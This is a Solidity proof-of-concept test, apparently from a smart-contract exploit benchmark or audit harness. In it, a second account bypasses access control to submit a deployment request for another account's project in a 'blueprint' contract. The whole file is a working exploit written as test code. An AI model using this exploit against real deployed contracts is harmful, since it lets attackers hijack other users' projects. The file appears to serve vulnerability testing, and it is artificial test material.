// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_128_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address attacker = address(0xB0B);
        _attacker(attacker);

        // Account A creates a project with a proposal request
        bytes32 pid = bytes32(uint256(0x1234));
        vm.prank(address(0xA11CE));
        blueprint.createProjectIDAndProposalRequest(pid, "base64RecParam", "serverURL");

        // Account B attempts to submit a deployment request for A's project
        bytes memory data = abi.encodeWithSelector(
            blueprint.createProjectIDAndPrivateDeploymentRequest.selector,
            pid,
            "base64Proposal",
            address(0xBEEF),
            "serverURL"
        );
        bool ok = _bypass("secondAccountDeploymentForOthersProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");
    }
}
